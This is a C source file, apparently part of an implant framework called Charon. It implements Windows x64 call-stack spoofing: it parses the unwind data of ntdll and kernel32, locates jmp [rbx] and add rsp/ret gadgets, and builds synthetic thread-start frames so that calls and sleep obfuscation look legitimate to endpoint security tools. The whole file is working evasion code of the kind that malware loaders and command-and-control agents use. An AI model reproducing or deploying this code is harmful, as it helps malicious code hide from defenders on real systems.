#include "StackSpoof.h"
#include "Globals.h"
#include "Memory.h"
#include "PEBWalk.h"
#include <generated/BuildConfig.h>
#if CHARON_USE_HASH_SECTION
#include <generated/ApiHashes.h>
#endif

#define CHARON_MAX_UNWIND_CHAIN 16
#define CHARON_MAX_SPOOF_FRAME  0x100000U

/* 与 StackSpoof.S 硬编码偏移严格绑定 */
_Static_assert(sizeof(SPOOF_FRAME) == 16, "SPOOF_FRAME size must be 16 bytes");
_Static_assert(offsetof(SPOOF_FRAME, RetAddr) == 0x00, "SPOOF_FRAME.RetAddr offset mismatch");
_Static_assert(offsetof(SPOOF_FRAME, FrameSize) == 0x08, "SPOOF_FRAME.FrameSize offset mismatch");
_Static_assert(offsetof(SPOOF_CONFIG, GadJmpRbx) == 0x00, "SPOOF_CONFIG.GadJmpRbx offset mismatch");
_Static_assert(offsetof(SPOOF_CONFIG, GadFrameSize) == 0x08, "SPOOF_CONFIG.GadFrameSize offset mismatch");
_Static_assert(offsetof(SPOOF_CONFIG, Frame1RetAddr) == 0x10, "SPOOF_CONFIG.Frame1RetAddr offset mismatch");
_Static_assert(offsetof(SPOOF_CONFIG, Frame1Size) == 0x18, "SPOOF_CONFIG.Frame1Size offset mismatch");
_Static_assert(offsetof(SPOOF_CONFIG, BaseThreadRet) == 0x20, "SPOOF_CONFIG.BaseThreadRet offset mismatch");
_Static_assert(offsetof(SPOOF_CONFIG, BaseThreadSize) == 0x28, "SPOOF_CONFIG.BaseThreadSize offset mismatch");
_Static_assert(offsetof(SPOOF_CONFIG, RtlThreadRet) == 0x30, "SPOOF_CONFIG.RtlThreadRet offset mismatch");
_Static_assert(offsetof(SPOOF_CONFIG, RtlThreadSize) == 0x38, "SPOOF_CONFIG.RtlThreadSize offset mismatch");
_Static_assert(offsetof(SPOOF_CONFIG, Frame1PoolCount) == 0x40, "SPOOF_CONFIG.Frame1PoolCount offset mismatch");
_Static_assert(offsetof(SPOOF_CONFIG, Frame1Pool) == 0x48, "SPOOF_CONFIG.Frame1Pool offset mismatch");
_Static_assert(offsetof(SPOOF_CONFIG, SleepRetGadget) == 0xC8, "SPOOF_CONFIG.SleepRetGadget offset mismatch");
_Static_assert(offsetof(SPOOF_CONFIG, SleepFrameSize) == 0xD0, "SPOOF_CONFIG.SleepFrameSize offset mismatch");
_Static_assert(offsetof(Parameter, NumberOfParameter) == 0, "Parameter.NumberOfParameter offset mismatch");
_Static_assert(offsetof(Parameter, Par) == 8, "Parameter.Par offset mismatch");

SPOOF_CONFIG g_SpoofConfig = { 0 }; /* 由 StackSpoof.S 通过 .extern 引用 */
static LONG  g_SpoofInitState = 0;  /* 0=未初始化, 1=初始化中, 2=已就绪 */

static BOOL IsRangeInImage(DWORD imageSize, DWORD rva, SIZE_T size) {
    return rva <= imageSize && size <= (SIZE_T)(imageSize - rva);
}

static BOOL AddFrameSizeChecked(DWORD* totalSize, DWORD delta) {
    if (!totalSize || delta > CHARON_MAX_SPOOF_FRAME || *totalSize > CHARON_MAX_SPOOF_FRAME - delta) {
        return FALSE;
    }
    *totalSize += delta;
    return TRUE;
}

/** @brief 获取模块的 .text 节边界信息（遵循 CHARON_USE_HASH_SECTION 编译开关） */
static BOOL GetModuleTextSection(HMODULE mod, SectionInfo* outText) {
    if (!mod || !outText) {
        return FALSE;
    }
#if CHARON_USE_HASH_SECTION
    return GetSectionAddrByHash(mod, CHARON_HASH_SEC_TEXT, outText) ? TRUE : FALSE;
#else
    return GetSectionAddrByName(mod, ".text", outText) ? TRUE : FALSE;
#endif
}

/** @brief 提取模块 PE 异常目录（.pdata RUNTIME_FUNCTION 数组）与映像总大小 */
static BOOL GetModulePdata(HMODULE mod, PRUNTIME_FUNCTION* outTable, DWORD* outCount, DWORD* outImageSize) {
    if (!mod || !outTable || !outCount || !outImageSize) {
        return FALSE;
    }

    PIMAGE_NT_HEADERS64 nt = NULL;
    DWORD               imageSize = 0;
    if (!GetPeNtHeaders64(mod, &nt, &imageSize)) {
        return FALSE;
    }

    if (nt->OptionalHeader.NumberOfRvaAndSizes <= IMAGE_DIRECTORY_ENTRY_EXCEPTION) {
        return FALSE;
    }

    DWORD dirRva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION].VirtualAddress;
    DWORD dirSize = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION].Size;
    if (dirRva == 0 || dirSize < sizeof(RUNTIME_FUNCTION) || !IsRangeInImage(imageSize, dirRva, dirSize)) {
        return FALSE;
    }

    *outTable = (PRUNTIME_FUNCTION)((PBYTE)mod + dirRva);
    *outCount = dirSize / (DWORD)sizeof(RUNTIME_FUNCTION);
    *outImageSize = imageSize;
    return TRUE;
}

/** @brief 二分查找覆盖指定 RVA 的 RUNTIME_FUNCTION 条目 */
static PRUNTIME_FUNCTION LookupRuntimeFunction(PRUNTIME_FUNCTION table, DWORD count, DWORD rva) {
    if (!table || count == 0) {
        return NULL;
    }

    DWORD low = 0;
    DWORD high = count;
    while (low < high) {
        DWORD mid = low + (high - low) / 2;
        PRUNTIME_FUNCTION rf = &table[mid];
        if (rva < rf->BeginAddress) {
            high = mid;
        } else if (rva >= rf->EndAddress) {
            low = mid + 1;
        } else {
            return rf;
        }
    }

    return NULL;
}

BOOL CalcUnwindFrameSizeBounded(
    PBYTE             modBase,
    DWORD             imageSize,
    PRUNTIME_FUNCTION rf,
    DWORD*            outFrameSize,
    BYTE*             outPrologSize) {
    if (!modBase || !imageSize || !rf || !outFrameSize) {
        return FALSE;
    }
    if (rf->BeginAddress >= rf->EndAddress || rf->EndAddress > imageSize || rf->UnwindData == 0) {
        return FALSE;
    }

    DWORD             totalSize = 0;
    BYTE              firstProlog = 0;
    PRUNTIME_FUNCTION cur = rf;

    for (DWORD depth = 0; depth < CHARON_MAX_UNWIND_CHAIN; depth++) {
        /* 遵循 x64 PE 规范：UnwindData 最低位为 1 时指向另一个间接 RUNTIME_FUNCTION */
        DWORD indirHops = 0;
        while (cur->UnwindData & 1UL) {
            if (++indirHops >= CHARON_MAX_UNWIND_CHAIN) {
                return FALSE;
            }
            DWORD nextRva = cur->UnwindData & ~1UL;
            if ((nextRva & 3U) != 0 || !IsRangeInImage(imageSize, nextRva, sizeof(RUNTIME_FUNCTION))) {
                return FALSE;
            }
            cur = (PRUNTIME_FUNCTION)(modBase + nextRva);
            if (cur->BeginAddress >= cur->EndAddress || cur->EndAddress > imageSize || cur->UnwindData == 0) {
                return FALSE;
            }
        }

        DWORD infoRva = cur->UnwindData;
        if ((infoRva & 3U) != 0 || !IsRangeInImage(imageSize, infoRva, 4U)) {
            return FALSE;
        }

        PUNWIND_INFO info = (PUNWIND_INFO)(modBase + infoRva);
        if (info->Version != 1 && info->Version != 2) {
            return FALSE;
        }

        DWORD alignedCodes = ((DWORD)info->CountOfCodes + 1U) & ~1U;
        SIZE_T codesBytes = (SIZE_T)alignedCodes * sizeof(UNWIND_CODE);
        if (!IsRangeInImage(imageSize, infoRva, 4U + codesBytes)) {
            return FALSE;
        }

        if (depth == 0) {
            firstProlog = info->SizeOfProlog;
        }
        if (info->FrameRegister != 0) {
            return FALSE;
        }

        BYTE i = 0;
        while (i < info->CountOfCodes) {
            UNWIND_CODE code = info->UnwindCode[i];
            switch (code.UnwindOp) {
            case UWOP_PUSH_NONVOL:
                if (!AddFrameSizeChecked(&totalSize, 8U)) {
                    return FALSE;
                }
                i += 1;
                break;

            case UWOP_ALLOC_SMALL:
                if (!AddFrameSizeChecked(&totalSize, ((DWORD)code.OpInfo * 8U) + 8U)) {
                    return FALSE;
                }
                i += 1;
                break;

            case UWOP_ALLOC_LARGE:
                if (code.OpInfo == 0) {
                    if (i + 1 >= info->CountOfCodes) {
                        return FALSE;
                    }
                    if (!AddFrameSizeChecked(&totalSize, (DWORD)info->UnwindCode[i + 1].FrameOffset * 8U)) {
                        return FALSE;
                    }
                    i += 2;
                } else if (code.OpInfo == 1) {
                    if (i + 2 >= info->CountOfCodes) {
                        return FALSE;
                    }
                    DWORD lowPart = (DWORD)info->UnwindCode[i + 1].FrameOffset;
                    DWORD highPart = (DWORD)info->UnwindCode[i + 2].FrameOffset;
                    if (!AddFrameSizeChecked(&totalSize, (highPart << 16) | lowPart)) {
                        return FALSE;
                    }
                    i += 3;
                } else {
                    return FALSE;
                }
                break;

            case UWOP_SAVE_NONVOL:
            case UWOP_SAVE_XMM128:
                if (i + 1 >= info->CountOfCodes) {
                    return FALSE;
                }
                i += 2;
                break;

            case UWOP_SAVE_NONVOL_FAR:
            case UWOP_SAVE_XMM128_FAR:
                if (i + 2 >= info->CountOfCodes) {
                    return FALSE;
                }
                i += 3;
                break;

            /* 保守拒绝 UWOP_EPILOG / UWOP_SPARE_CODE / UWOP_SET_FPREG / UWOP_PUSH_MACHFRAME */
            case UWOP_EPILOG:
            case UWOP_SPARE_CODE:
            case UWOP_SET_FPREG:
            case UWOP_PUSH_MACHFRAME:
            default:
                return FALSE;
            }
        }

        if (!(info->Flags & UNW_FLAG_CHAININFO)) {
            break;
        }

        if (!IsRangeInImage(imageSize, infoRva, 4U + codesBytes + sizeof(RUNTIME_FUNCTION))) {
            return FALSE;
        }
        cur = (PRUNTIME_FUNCTION)&info->UnwindCode[alignedCodes];
        if (cur->BeginAddress >= cur->EndAddress || cur->EndAddress > imageSize || cur->UnwindData == 0) {
            return FALSE;
        }
        if (depth + 1 == CHARON_MAX_UNWIND_CHAIN) {
            return FALSE;
        }
    }

    if (totalSize == 0 || (totalSize & 0xF) != 8) {
        return FALSE;
    }

    *outFrameSize = totalSize;
    if (outPrologSize) {
        *outPrologSize = firstProlog;
    }
    return TRUE;
}

/**
 * @brief 在函数 prologue 之后启发式扫描 call 指令，返回紧随 call 后的返回地址
 *
 * @note 字节扫描并非完整 x64 指令解码器；仅校验目标落在映像合法区间与对齐位置。
 */
static BOOL FindCallAfterInFunc(
    PBYTE             modBase,
    DWORD             imageSize,
    PBYTE             textStart,
    PBYTE             textEnd,
    PRUNTIME_FUNCTION rf,
    BYTE              prologSize,
    PVOID*            outRetAddr) {
    if (!modBase || !imageSize || !textStart || !textEnd || !rf || !outRetAddr) {
        return FALSE;
    }

    PBYTE funcStart = modBase + rf->BeginAddress;
    PBYTE funcEnd = modBase + rf->EndAddress;
    PBYTE scanStart = funcStart + prologSize;

    if (scanStart < textStart) {
        scanStart = textStart;
    }
    if (funcEnd > textEnd) {
        funcEnd = textEnd;
    }
    if (scanStart >= funcEnd) {
        return FALSE;
    }

    for (PBYTE p = scanStart; p + 6 <= funcEnd; p++) {
        /* 匹配 call qword ptr [rip + disp32] (FF 15 xx xx xx xx)，校验槽位在映像内且 8 字节对齐 */
        if (p[0] == 0xFF && p[1] == 0x15) {
            int32_t disp = *(int32_t*)(p + 2);
            intptr_t slotOff = (intptr_t)((p + 6) - modBase) + (intptr_t)disp;
            if (slotOff >= 0 &&
                (SIZE_T)slotOff <= imageSize &&
                (SIZE_T)(imageSize - (DWORD)slotOff) >= sizeof(PVOID) &&
                ((slotOff & (intptr_t)(sizeof(PVOID) - 1)) == 0)) {
                *outRetAddr = (PVOID)(p + 6);
                return TRUE;
            }
        }
        /* 匹配 call rel32 (E8 xx xx xx xx)，校验目标落在当前 .text 节内 */
        if (p[0] == 0xE8) {
            int32_t rel = *(int32_t*)(p + 1);
            intptr_t nextOff = (intptr_t)((p + 5) - modBase);
            intptr_t targetOff = nextOff + (intptr_t)rel;
            intptr_t textMinOff = (intptr_t)(textStart - modBase);
            intptr_t textMaxOff = (intptr_t)(textEnd - modBase);
            if (targetOff >= textMinOff && targetOff < textMaxOff) {
                *outRetAddr = (PVOID)(p + 5);
                return TRUE;
            }
        }
    }

    return FALSE;
}

/** @brief 在 ntdll 中搜索满足最小栈帧容量（优先 >= 0x68 支持 12 参，回退 >= 0x38）的 jmp qword ptr [rbx] */
static BOOL FindJmpRbxFrame(HMODULE ntdllMod, PVOID* outGad, DWORD* outSize) {
    SectionInfo       ntText = { 0 };
    PRUNTIME_FUNCTION table = NULL;
    DWORD             count = 0;
    DWORD             imageSize = 0;

    if (!GetModuleTextSection(ntdllMod, &ntText) || !GetModulePdata(ntdllMod, &table, &count, &imageSize)) {
        return FALSE;
    }

    PBYTE modBase = (PBYTE)ntdllMod;
    PBYTE textStart = ntText.addr;
    PBYTE textEnd = ntText.addr + ntText.size;
    PVOID fallbackGad = NULL;
    DWORD fallbackSize = 0;

    for (DWORD i = 0; i < count; i++) {
        PRUNTIME_FUNCTION rf = &table[i];
        DWORD             frameSize = 0;
        BYTE              prologSize = 0;
        if (!CalcUnwindFrameSizeBounded(modBase, imageSize, rf, &frameSize, &prologSize) || frameSize < 0x38) {
            continue;
        }

        PBYTE scanStart = modBase + rf->BeginAddress + prologSize;
        PBYTE scanEnd = modBase + rf->EndAddress;
        if (scanStart < textStart) {
            scanStart = textStart;
        }
        if (scanEnd > textEnd) {
            scanEnd = textEnd;
        }

        for (PBYTE p = scanStart; p + 2 <= scanEnd; p++) {
            if (p[0] == 0xFF && p[1] == 0x23) {
                if (frameSize >= 0x68) {
                    *outGad = (PVOID)p;
                    *outSize = frameSize;
                    return TRUE;
                }
                if (!fallbackGad) {
                    fallbackGad = (PVOID)p;
                    fallbackSize = frameSize;
                }
                break;
            }
        }
    }

    if (fallbackGad) {
        *outGad = fallbackGad;
        *outSize = fallbackSize;
        return TRUE;
    }

    return FALSE;
}

/** @brief 在 ntdll .text 中搜索匹配 .pdata 帧大小的 add rsp, imm8; ret 干净尾声帧（供 SleepObf 合成栈使用） */
static BOOL FindSleepRetFrame(HMODULE ntdllMod, PVOID* outGadget, DWORD* outSize) {
    SectionInfo       ntText = { 0 };
    PRUNTIME_FUNCTION table = NULL;
    DWORD             count = 0;
    DWORD             imageSize = 0;

    if (!GetModuleTextSection(ntdllMod, &ntText) || !GetModulePdata(ntdllMod, &table, &count, &imageSize)) {
        return FALSE;
    }

    PBYTE modBase = (PBYTE)ntdllMod;
    PBYTE textStart = ntText.addr;
    PBYTE textEnd = ntText.addr + ntText.size;

    for (DWORD i = 0; i < count; i++) {
        PRUNTIME_FUNCTION rf = &table[i];
        DWORD             frameSize = 0;
        BYTE              prologSize = 0;
        if (!CalcUnwindFrameSizeBounded(modBase, imageSize, rf, &frameSize, &prologSize)) {
            continue;
        }
        if (frameSize < 0x28 || frameSize > 0x78 || (frameSize & 0xF) != 8) {
            continue;
        }

        PBYTE scanStart = modBase + rf->BeginAddress + prologSize;
        PBYTE scanEnd = modBase + rf->EndAddress;
        if (scanStart < textStart) {
            scanStart = textStart;
        }
        if (scanEnd > textEnd) {
            scanEnd = textEnd;
        }

        for (PBYTE p = scanStart; p + 5 <= scanEnd; p++) {
            if (p[0] == 0x48 && p[1] == 0x83 && p[2] == 0xC4 && p[3] == (BYTE)frameSize && p[4] == 0xC3) {
                *outGadget = (PVOID)p;
                *outSize = frameSize;
                return TRUE;
            }
        }
    }

    return FALSE;
}

/** @brief 从指定系统模块的导出表（EAT）中收集带合法 call 返回地址的干净中间栈帧 */
static VOID CollectExportedCallFrames(
    HMODULE      mod,
    PVOID        excludeRet,
    SPOOF_FRAME* pool,
    DWORD        maxTotal,
    DWORD        maxFromMod,
    DWORD*       ioCount) {
    SectionInfo       text = { 0 };
    PRUNTIME_FUNCTION table = NULL;
    DWORD             count = 0;
    DWORD             imageSize = 0;
    EAT_INFO          eat = { 0 };

    if (!mod || !pool || !ioCount || *ioCount >= maxTotal) {
        return;
    }
    if (!GetModuleTextSection(mod, &text) ||
        !GetModulePdata(mod, &table, &count, &imageSize) ||
        !GetEatInfo(mod, &eat) ||
        !eat.NumberOfNames ||
        !eat.AddressOfNameOrdinals) {
        return;
    }

    PBYTE modBase = eat.Base;
    PBYTE textStart = text.addr;
    PBYTE textEnd = text.addr + text.size;
    DWORD textRvaMin = (DWORD)(textStart - modBase);
    DWORD textRvaMax = (DWORD)(textEnd - modBase);
    DWORD added = 0;
    DWORD step = eat.NumberOfNames > 128 ? eat.NumberOfNames / 64 : 1;

    for (DWORD i = 0; i < eat.NumberOfNames && *ioCount < maxTotal && added < maxFromMod; i += step) {
        WORD ord = eat.AddressOfNameOrdinals[i];
        if (ord >= eat.NumberOfFunctions) {
            continue;
        }
        DWORD funcRva = eat.AddressOfFunctions[ord];
        if (funcRva >= eat.EatRva && funcRva < eat.EatRva + eat.EatSize) {
            continue;
        }
        if (funcRva < textRvaMin || funcRva >= textRvaMax) {
            continue;
        }

        PRUNTIME_FUNCTION rf = LookupRuntimeFunction(table, count, funcRva);
        if (!rf || rf->BeginAddress != funcRva) {
            continue;
        }

        DWORD frameSize = 0;
        BYTE  prologSize = 0;
        if (!CalcUnwindFrameSizeBounded(modBase, imageSize, rf, &frameSize, &prologSize) || frameSize < 0x28) {
            continue;
        }

        PVOID retAddr = NULL;
        if (!FindCallAfterInFunc(modBase, imageSize, textStart, textEnd, rf, prologSize, &retAddr) ||
            retAddr == excludeRet) {
            continue;
        }

        BOOL dup = FALSE;
        for (DWORD j = 0; j < *ioCount; j++) {
            if (pool[j].RetAddr == retAddr) {
                dup = TRUE;
                break;
            }
        }
        if (!dup) {
            pool[*ioCount].RetAddr = retAddr;
            pool[*ioCount].FrameSize = frameSize;
            (*ioCount)++;
            added++;
        }
    }
}

/** @brief 从指定系统模块收集多个带合法 call 返回地址的干净中间栈帧（回退路径） */
static VOID CollectCleanCallFrames(
    HMODULE      mod,
    PVOID        excludeRet,
    SPOOF_FRAME* pool,
    DWORD        maxTotal,
    DWORD        maxFromMod,
    DWORD*       ioCount) {
    SectionInfo       text = { 0 };
    PRUNTIME_FUNCTION table = NULL;
    DWORD             count = 0;
    DWORD             imageSize = 0;

    if (!pool || !ioCount || *ioCount >= maxTotal) {
        return;
    }
    if (!GetModuleTextSection(mod, &text) || !GetModulePdata(mod, &table, &count, &imageSize)) {
        return;
    }

    PBYTE modBase = (PBYTE)mod;
    PBYTE textStart = text.addr;
    PBYTE textEnd = text.addr + text.size;
    DWORD added = 0;
    DWORD step = count > 64 ? count / 32 : 1;

    for (DWORD i = 0; i < count && *ioCount < maxTotal && added < maxFromMod; i += step) {
        PRUNTIME_FUNCTION rf = &table[i];
        DWORD             frameSize = 0;
        BYTE              prologSize = 0;
        if (!CalcUnwindFrameSizeBounded(modBase, imageSize, rf, &frameSize, &prologSize) || frameSize < 0x28) {
            continue;
        }

        PVOID retAddr = NULL;
        if (FindCallAfterInFunc(modBase, imageSize, textStart, textEnd, rf, prologSize, &retAddr) &&
            retAddr != excludeRet) {
            pool[*ioCount].RetAddr = retAddr;
            pool[*ioCount].FrameSize = frameSize;
            (*ioCount)++;
            added++;
        }
    }
}

/** @brief 解析锚点函数（BaseThreadInitThunk / RtlUserThreadStart）的栈帧大小与 call 返回点 */
static BOOL ResolveAnchorFrame(HMODULE mod, PVOID funcAddr, PVOID* outRet, DWORD* outSize) {
    if (!mod || !funcAddr || !outRet || !outSize) {
        return FALSE;
    }

    SectionInfo       text = { 0 };
    PRUNTIME_FUNCTION table = NULL;
    DWORD             count = 0;
    DWORD             imageSize = 0;
    if (!GetModuleTextSection(mod, &text) || !GetModulePdata(mod, &table, &count, &imageSize)) {
        return FALSE;
    }

    PBYTE modBase = (PBYTE)mod;
    if ((PBYTE)funcAddr < modBase || (SIZE_T)((PBYTE)funcAddr - modBase) >= imageSize) {
        return FALSE;
    }
    DWORD             rva = (DWORD)((PBYTE)funcAddr - modBase);
    PRUNTIME_FUNCTION rf = LookupRuntimeFunction(table, count, rva);
    if (!rf) {
        return FALSE;
    }

    DWORD frameSize = 0;
    BYTE  prologSize = 0;
    if (!CalcUnwindFrameSizeBounded(modBase, imageSize, rf, &frameSize, &prologSize)) {
        return FALSE;
    }

    return FindCallAfterInFunc(modBase, imageSize, text.addr, text.addr + text.size, rf, prologSize, outRet)
        ? (*outSize = frameSize, TRUE)
        : FALSE;
}

/**
 * @brief 初始化 Moonwalk 合成栈帧配置（解析系统模块 .pdata / UNWIND_INFO，线程安全一次性发布）
 *
 * @return BOOL  全部合成帧与 Gadget 解析成功返回 TRUE，否则返回 FALSE
 */
BOOL InitSpoofConfig(VOID) {
    for (;;) {
        LONG state = __atomic_load_n(&g_SpoofInitState, __ATOMIC_ACQUIRE);
        if (state == 2) {
            return TRUE;
        }
        if (state == 1) {
            _mm_pause();
            continue;
        }

        LONG expected = 0;
        if (__atomic_compare_exchange_n(&g_SpoofInitState, &expected, 1, 0, __ATOMIC_ACQ_REL, __ATOMIC_ACQUIRE)) {
            break;
        }
    }

    SPOOF_CONFIG cfg = { 0 };
    BOOL         ok = FALSE;

    if (FindJmpRbxFrame(pNtdll, &cfg.GadJmpRbx, &cfg.GadFrameSize) &&
        FindSleepRetFrame(pNtdll, &cfg.SleepRetGadget, &cfg.SleepFrameSize) &&
        ResolveAnchorFrame(pKernel32, (PVOID)API.BaseThreadInitThunk, &cfg.BaseThreadRet, &cfg.BaseThreadSize) &&
        ResolveAnchorFrame(pNtdll, (PVOID)API.RtlUserThreadStart, &cfg.RtlThreadRet, &cfg.RtlThreadSize)) {
        CollectExportedCallFrames(
            pKernel32, cfg.BaseThreadRet, cfg.Frame1Pool, CHARON_SPOOF_POOL_SIZE, 4, &cfg.Frame1PoolCount);
        CollectExportedCallFrames(
            pNtdll, cfg.RtlThreadRet, cfg.Frame1Pool, CHARON_SPOOF_POOL_SIZE, 4, &cfg.Frame1PoolCount);
        if (cfg.Frame1PoolCount == 0) {
            CollectCleanCallFrames(
                pKernel32, cfg.BaseThreadRet, cfg.Frame1Pool, CHARON_SPOOF_POOL_SIZE, 4, &cfg.Frame1PoolCount);
            CollectCleanCallFrames(
                pNtdll, cfg.RtlThreadRet, cfg.Frame1Pool, CHARON_SPOOF_POOL_SIZE, 4, &cfg.Frame1PoolCount);
        }
        if (cfg.Frame1PoolCount > 0) {
            cfg.Frame1RetAddr = cfg.Frame1Pool[0].RetAddr;
            cfg.Frame1Size = cfg.Frame1Pool[0].FrameSize;

            g_SpoofConfig.GadFrameSize = cfg.GadFrameSize;
            g_SpoofConfig.Frame1RetAddr = cfg.Frame1RetAddr;
            g_SpoofConfig.Frame1Size = cfg.Frame1Size;
            g_SpoofConfig.BaseThreadRet = cfg.BaseThreadRet;
            g_SpoofConfig.BaseThreadSize = cfg.BaseThreadSize;
            g_SpoofConfig.RtlThreadRet = cfg.RtlThreadRet;
            g_SpoofConfig.RtlThreadSize = cfg.RtlThreadSize;
            g_SpoofConfig.Frame1PoolCount = cfg.Frame1PoolCount;
            for (DWORD i = 0; i < CHARON_SPOOF_POOL_SIZE; i++) {
                g_SpoofConfig.Frame1Pool[i] = cfg.Frame1Pool[i];
            }
            g_SpoofConfig.SleepRetGadget = cfg.SleepRetGadget;
            g_SpoofConfig.SleepFrameSize = cfg.SleepFrameSize;
            __atomic_store_n(&g_SpoofConfig.GadJmpRbx, cfg.GadJmpRbx, __ATOMIC_RELEASE);
            ok = TRUE;
        }
    }

    __atomic_store_n(&g_SpoofInitState, ok ? 2 : 0, __ATOMIC_RELEASE);
    return ok;
}

/**
 * @brief 初始化并返回 ntdll .text 节中的 jmp qword ptr [rbx] gadget 地址
 *
 * @return PVOID  成功返回 gadget 地址，失败返回 NULL
 */
PVOID InitSpoofGadget(VOID) {
    if (!InitSpoofConfig()) {
        return NULL;
    }
    return g_SpoofConfig.GadJmpRbx;
}
